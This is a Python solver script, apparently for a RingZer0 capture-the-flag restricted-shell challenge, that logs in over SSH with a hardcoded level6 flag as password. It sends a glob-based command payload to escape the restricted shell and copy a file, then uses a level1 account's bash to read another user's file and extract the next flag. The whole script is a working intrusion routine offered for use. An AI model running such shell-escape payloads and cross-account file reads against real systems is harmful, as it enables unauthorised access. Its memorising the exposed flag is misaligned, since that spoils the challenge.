#!/usr/bin/env python3
import os
import re
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")
LEVEL6_PASS = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.5
        time.sleep(0.05)
    return "".join(chunks)


def connect(port, user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    return client, chan


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    transcript = [f"NONCE={nonce}\n"]

    l6_client, l6 = connect(10253, "level6", LEVEL6_PASS)
    transcript.append("===== LEVEL6 COPY =====\n")
    transcript.append(read_some(l6, 3.0))
    payload = "uniq [a-z][a-z][a-z][a-z].[a-z][a-z][a-z] A"
    l6.sendall(payload + "\n")
    transcript.append(f"$ {payload}\n")
    transcript.append(read_some(l6, 3.0))
    l6.close()
    l6_client.close()

    l1_client, l1 = connect(10218, "level1", "level1")
    transcript.append("\n===== LEVEL1 READ COPY =====\n")
    transcript.append(read_some(l1, 3.0))
    l1.sendall("bash\n")
    transcript.append("$ bash\n")
    transcript.append(read_some(l1, 1.5))
    py = (
        "python3 - <<'PY' >&2\n"
        f"print('NONCE_ECHO={nonce}')\n"
        "print(open('/home/level6/A','r').read())\n"
        "PY\n"
    )
    l1.sendall(py)
    transcript.append("$ <level1 read /home/level6/A>\n")
    transcript.append(read_some(l1, 6.0))
    l1.close()
    l1_client.close()

    text = "".join(transcript)
    print(text, end="")
    flags = FLAG_RE.findall(text)
    if not flags:
        print("NO_FLAG")
        print(f"NONCE_ECHO={nonce}")
        return 1
    print(f"LEVEL6_FLAG={flags[-1]}")
    print(f"NONCE_ECHO={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
